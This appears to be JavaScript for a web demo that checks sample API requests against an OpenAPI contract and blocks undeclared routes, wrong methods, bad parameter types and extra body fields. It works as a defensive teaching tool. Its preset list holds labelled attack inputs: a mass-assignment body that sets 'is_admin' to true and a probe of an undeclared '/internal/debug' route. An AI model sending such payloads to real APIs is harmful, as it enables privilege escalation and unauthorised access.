                  required: ['email', 'name'],
                  additionalProperties: false,
                  properties: {
                    email: { type: 'string' },
                    name: { type: 'string' }
                  }
                }
              }
            }
          }
        }
      },
      '/api/v1/orders/{id}': {
        get: {
          parameters: [{ name: 'id', in: 'path', required: true, schema: { type: 'integer' } }]
        }
      }
    }
  };
  document.getElementById('oas-spec').value = JSON.stringify(DEFAULT_OAS, null, 2);

  function matchRoute(template, actualPath) {
    const tSegs = template.split('/').filter(Boolean);
    const aSegs = actualPath.split('?')[0].split('/').filter(Boolean);
    if (tSegs.length !== aSegs.length) return null;
    const params = {};
    for (let i = 0; i < tSegs.length; i++) {
      if (tSegs[i].startsWith('{') && tSegs[i].endsWith('}')) {
        params[tSegs[i].slice(1, -1)] = aSegs[i];
      } else if (tSegs[i] !== aSegs[i]) {
        return null;
      }
    }
    return params;
  }

  function runOas() {
    const t0 = performance.now();
    const method = document.getElementById('oas-method').value.toLowerCase();
    const reqPath = document.getElementById('oas-path').value.trim();
    const bodyText = document.getElementById('oas-body').value.trim();
    const violations = [];
    let matchedTemplate = null;

    let spec;
    try { spec = JSON.parse(document.getElementById('oas-spec').value); }
    catch (e) { violations.push({ type: 'invalid_spec', msg: 'Spec JSON parse error: ' + e.message }); }

    if (spec && spec.paths) {
      let pathParams = null;
      let pathItem = null;
      for (const [tpl, item] of Object.entries(spec.paths)) {
        const m = matchRoute(tpl, reqPath);
        if (m !== null) { matchedTemplate = tpl; pathParams = m; pathItem = item; break; }
      }
      if (!pathItem) {
        violations.push({ type: 'shadow_endpoint', msg: 'Undocumented shadow route "' + reqPath + '" is not declared in OpenAPI spec' });
      } else if (!pathItem[method]) {
        violations.push({ type: 'disallowed_method', msg: 'Method ' + method.toUpperCase() + ' not allowed on ' + matchedTemplate });
      } else {
        const op = pathItem[method];
        for (const p of (op.parameters || [])) {
          if (p.in === 'path' && pathParams[p.name] !== undefined) {
            const val = pathParams[p.name];
            if (p.schema && p.schema.type === 'integer' && !/^-?\\d+$/.test(val)) {
              violations.push({ type: 'invalid_param_type', msg: 'Path param "' + p.name + '" expected integer, got "' + val + '"' });
            }
          }
        }
        const rbSchema = op.requestBody && op.requestBody.content && op.requestBody.content['application/json'] && op.requestBody.content['application/json'].schema;
        if (rbSchema) {
          let bodyObj = null;
          try { bodyObj = bodyText ? JSON.parse(bodyText) : null; }
          catch { violations.push({ type: 'invalid_json', msg: 'Request body is not valid JSON' }); }
          if (bodyObj && typeof bodyObj === 'object' && !Array.isArray(bodyObj)) {
            for (const reqField of (rbSchema.required || [])) {
              if (!(reqField in bodyObj)) violations.push({ type: 'missing_required_field', msg: 'Missing required property "' + reqField + '"' });
            }
            const allowedProps = Object.keys(rbSchema.properties || {});
            if (rbSchema.additionalProperties === false) {
              for (const k of Object.keys(bodyObj)) {
                if (!allowedProps.includes(k)) {
                  violations.push({ type: 'mass_assignment', msg: 'Unexpected extra property "' + k + '" rejected (additionalProperties: false)' });
                }
              }
            }
          }
        }
      }
    }

    const elapsed = (performance.now() - t0).toFixed(2);
    const blocked = violations.length > 0;
    const out = document.getElementById('oas-out');
    out.className = 'pg-verdict ' + (blocked ? 'block' : 'allow');
    out.innerHTML =
      '<div class="pg-row" style="justify-content:space-between">' +
        '<span class="pg-badge ' + (blocked ? 'block' : 'allow') + '">' + (blocked ? 'BLOCKED (OPENAPI ENFORCE)' : 'ALLOW (SCHEMA VALID)') + '</span>' +
        '<span style="font-family:monospace;font-size:.8rem;color:var(--muted)">' + elapsed + ' ms</span>' +
      '</div>' +
      '<div class="pg-kv">' +
        '<div class="pg-metric"><div class="k">Matched Template</div><div class="v">' + esc(matchedTemplate || 'UNDECLARED') + '</div></div>' +
        '<div class="pg-metric"><div class="k">Violations</div><div class="v">' + violations.length + '</div></div>' +
      '</div>' +
      '<div class="pg-metric" style="margin-top:10px"><div class="k">Contract Validation Details</div><div class="v">' +
        (blocked ? violations.map((v) => '[' + esc(v.type) + '] ' + esc(v.msg)).join('<br/>') : 'Request conforms strictly to OpenAPI 3.0 contract (no shadow route or mass assignment)') +
      '</div></div>';
  }

  const OAS_PRESETS = [
    { kind: 'benign', label: 'Valid: Create User', method: 'POST', path: '/api/v1/users', body: '{"email":"dev@example.com","name":"Ada Lovelace"}' },
    { kind: 'benign', label: 'Valid: Get Order #42', method: 'GET', path: '/api/v1/orders/42', body: '' },
    { kind: 'attack', label: 'Attack: Mass Assignment (is_admin)', method: 'POST', path: '/api/v1/users', body: '{"email":"eve@evil.test","name":"Eve","role":"admin","is_admin":true}' },
    { kind: 'attack', label: 'Attack: Shadow Route /internal/debug', method: 'GET', path: '/api/v1/internal/debug', body: '' },
    { kind: 'attack', label: 'Attack: Bad Path Param Type', method: 'GET', path: '/api/v1/orders/not-an-integer', body: '' },
  ];
  const oasPresetBox = document.getElementById('oas-presets');
  OAS_PRESETS.forEach((p) => {
    const b = document.createElement('button');
    b.type = 'button';
    b.className = 'pg-chip ' + p.kind;
    b.textContent = p.label;
    b.addEventListener('click', () => {
      document.getElementById('oas-method').value = p.method;
      document.getElementById('oas-path').value = p.path;
      document.getElementById('oas-body').value = p.body;
      runOas();
    });
    oasPresetBox.appendChild(b);
  });
  ['oas-method','oas-path','oas-body','oas-spec'].forEach((id) => {
    document.getElementById(id).addEventListener('input', runOas);
    document.getElementById(id).addEventListener('change', runOas);
  });
  runOas();
})();
`;
